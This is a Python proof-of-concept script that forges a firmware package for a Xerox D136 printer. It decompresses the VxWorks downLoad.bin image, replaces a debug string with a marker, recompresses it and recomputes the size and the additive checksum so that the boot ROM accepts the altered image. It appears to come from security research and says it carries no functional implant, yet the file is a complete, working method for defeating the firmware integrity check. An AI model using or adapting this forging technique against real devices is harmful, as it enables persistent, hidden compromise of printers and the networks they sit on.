#!/usr/bin/env python3
"""B10-03 - build a forged firmware package for the Xerox D136 (software 35.02.21).

The `dlID` block that the package stores at flash 0xF8000000 is the "downLoad.bin": the VxWorks
image that the MiniOS boot ROM inflates to 0x00010000 and starts on the next boot.  It is protected
only by (a) the 4-byte tag `dlID`, (b) the Adler-32 value inside the zlib stream and (c) a plaintext
32-bit additive checksum in the record.  This script modifies that image, recompresses it and
rewrites size / checksum - everything an attacker needs to know is the additive sum:

    checksum = sum of big-endian 32-bit words over `size` bytes starting at record+0x20
               (routine 0xFFF1A794 in the MiniOS boot ROM; reproduces 0x7F2A231F for the shipped file)

The modified image only carries a marker string; it is a proof that the package is accepted, not a
functional implant.  Python standard library only.

Usage: python3 -I forge_package.py <original .bin> <output .bin>
"""
import hashlib
import struct
import sys
import zlib

MARKER = b'B10-03 FORGED downLoad.bin.'         # replaces a debug string of downLdr (same length, 27 bytes)
VICTIM = b'downLdr:force download mode'


def word_sum(data, size):
    """Mirror of MiniOS 0xFFF1A794(base, size, unit=4): sum BE32 words while offset < size."""
    return sum(struct.unpack_from('>I', data, o)[0] for o in range(0, size, 4)) & 0xffffffff


def forge(bin_):
    dl_addr, dl_size, dl_rel = struct.unpack_from('>III', bin_, 0x380)      # table entry -> dlID block
    off = dl_rel + 0x314
    block = bin_[off:off + dl_size]
    tag, ident, size, csum = struct.unpack_from('>4sIII', block, 0)
    assert tag == b'dlID' and word_sum(block[0x20:], size) == csum, 'unexpected dlID record'
    payload = zlib.decompress(block[0x21:0x21 + size - 3])
    assert payload.count(VICTIM) == 1 and len(MARKER) == len(VICTIM)
    z = zlib.compress(payload.replace(VICTIM, MARKER), 9)
    new_size, new_csum = len(z) + 3, None
    new = bytearray(block[:0x20])
    new[8:16] = struct.pack('>II', new_size, 0)          # size and CheckSum fields
    new += b'\x08' + z
    new += b'\xff' * (dl_size - len(new))                # keep the block length of the package table
    new_csum = word_sum(new[0x20:], new_size)
    new[12:16] = struct.pack('>I', new_csum)
    out = bin_[:off] + bytes(new) + bin_[off + dl_size:]
    return out, new_csum, new_size, payload


def main():
    bin_ = open(sys.argv[1], 'rb').read()
    out, csum, size, payload = forge(bin_)
    open(sys.argv[2], 'wb').write(out)
    print('original .bin sha256 %s' % hashlib.sha256(bin_).hexdigest())
    print('forged   .bin sha256 %s  (%d bytes, same length)' % (hashlib.sha256(out).hexdigest(), len(out)))
    o_size, o_csum = struct.unpack_from('>II', bin_, 0x404)
    print('dlID record: Size 0x%X -> 0x%X, CheckSum 0x%08X -> 0x%08X (additive word sum recomputed)' % (
        o_size, size, o_csum, csum))
    print('downLoad.bin patched: %r -> %r, recompressed with zlib (Adler-32 rewritten by zlib)' % (VICTIM, MARKER))


if __name__ == '__main__':
    main()
